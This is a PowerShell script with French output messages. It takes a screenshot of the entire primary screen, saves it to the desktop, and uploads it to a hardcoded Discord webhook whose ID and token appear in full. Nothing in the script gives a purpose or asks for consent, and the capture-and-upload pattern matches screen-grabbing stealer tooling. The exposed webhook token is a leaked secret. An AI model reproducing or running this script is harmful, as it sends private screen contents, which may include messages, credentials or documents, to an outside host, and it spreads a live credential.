Add-Type -AssemblyName System.Drawing
Add-Type -AssemblyName System.Windows.Forms

$bounds = [System.Windows.Forms.Screen]::PrimaryScreen.Bounds

$bitmap = New-Object System.Drawing.Bitmap(
    $bounds.Width,
    $bounds.Height
)

$graphics = [System.Drawing.Graphics]::FromImage($bitmap)

$graphics.CopyFromScreen(
    $bounds.Location,
    [System.Drawing.Point]::Empty,
    $bounds.Size
)

$path = "$env:USERPROFILE\Desktop\IMGZOZO.png"

$bitmap.Save($path, [System.Drawing.Imaging.ImageFormat]::Png)

$graphics.Dispose()
$bitmap.Dispose()

Write-Host "Capture enregistrée : $path"




$WebhookURL = "https://discord.com/api/webhooks/1575875173217992704/2jy1rQjB6oeWo0u3s6bInogctECJLXURZB3-EKjgDumDZe1sHCoOlELyay2XtxByXUZj"

$ImagePath = Join-Path ([Environment]::GetFolderPath("Desktop")) "IMGZOZO.png"



# ==========================================
# VERIFICATION
# ==========================================

if ($WebhookURL -notmatch '^https://discord\.com/api/webhooks/\d+/[^/]+$') {
    Write-Host "Webhook invalide !" -ForegroundColor Red
    exit
}

if (!(Test-Path -LiteralPath $ImagePath -PathType Leaf)) {
    Write-Host "Image introuvable !" -ForegroundColor Red
    exit
}


# ==========================================
# ENVOI DISCORD
# ==========================================

$Client = $null
$Form = $null
$Response = $null

try {
    Add-Type -AssemblyName System.Net.Http

    $Client = New-Object System.Net.Http.HttpClient
    $Form = New-Object System.Net.Http.MultipartFormDataContent

    # Message
    $Payload = @{
        content = $Message
    } | ConvertTo-Json -Compress

    $JsonContent = New-Object System.Net.Http.StringContent(
        $Payload,
        [System.Text.Encoding]::UTF8,
        "application/json"
    )

    $Form.Add($JsonContent, "payload_json")

    # Image PNG
    $Bytes = [System.IO.File]::ReadAllBytes($ImagePath)

    $FileContent = New-Object System.Net.Http.ByteArrayContent(,$Bytes)

    $FileContent.Headers.ContentType =
        [System.Net.Http.Headers.MediaTypeHeaderValue]::Parse("image/png")

    $FileName = [System.IO.Path]::GetFileName($ImagePath)

    $Form.Add($FileContent, "files[0]", $FileName)

    Write-Host "Envoi de l'image..." -ForegroundColor Yellow

    $Response = $Client.PostAsync(
        $WebhookURL,
        $Form
    ).GetAwaiter().GetResult()

    if ($Response.IsSuccessStatusCode) {
        Write-Host "IMAGE ENVOYEE AVEC SUCCES !" -ForegroundColor Green
    }
    else {
        Write-Host "Erreur Discord : $([int]$Response.StatusCode)" -ForegroundColor Red

        $ErrorBody = $Response.Content.ReadAsStringAsync().GetAwaiter().GetResult()
        Write-Host $ErrorBody
    }
}
catch {
    Write-Host "Erreur : $($_.Exception.Message)" -ForegroundColor Red
}
finally {
    if ($Response) { $Response.Dispose() }
    if ($Form) { $Form.Dispose() }
    if ($Client) { $Client.Dispose() }
}

Write-Host "Termine."
